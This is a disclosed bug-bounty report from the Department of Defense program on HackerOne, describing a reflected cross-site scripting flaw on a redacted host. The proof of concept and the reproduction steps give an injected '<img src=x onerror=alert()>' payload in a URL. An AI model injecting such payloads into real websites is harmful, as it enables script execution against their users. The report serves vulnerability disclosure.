---
title: "XSS on https://████████/████' parameter"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1252020"
url: https://hackerone.com/reports/1252020
severity: medium
state: closed
published: 2022-04-07
submitted: 2021-07-05
fetched_at: 2026-11-04
immutable: true
---

# XSS on https://████████/████' parameter

## Report Details
- **Report ID**: 1252020
- **URL**: https://hackerone.com/reports/1252020
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-07-05T19:32:45.418Z
- **Disclosed**: 2022-04-07T19:57:50.131Z

## Reporter
- **Username**: homosec
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
PoC
```
https://█████/██████████<img%20src=x%20onerror=alert()>
```
███████

## Impact

XSS on https://████/

## System Host(s)
███

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Got to 
```
https://██████/███<img%20src=x%20onerror=alert()>
```

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
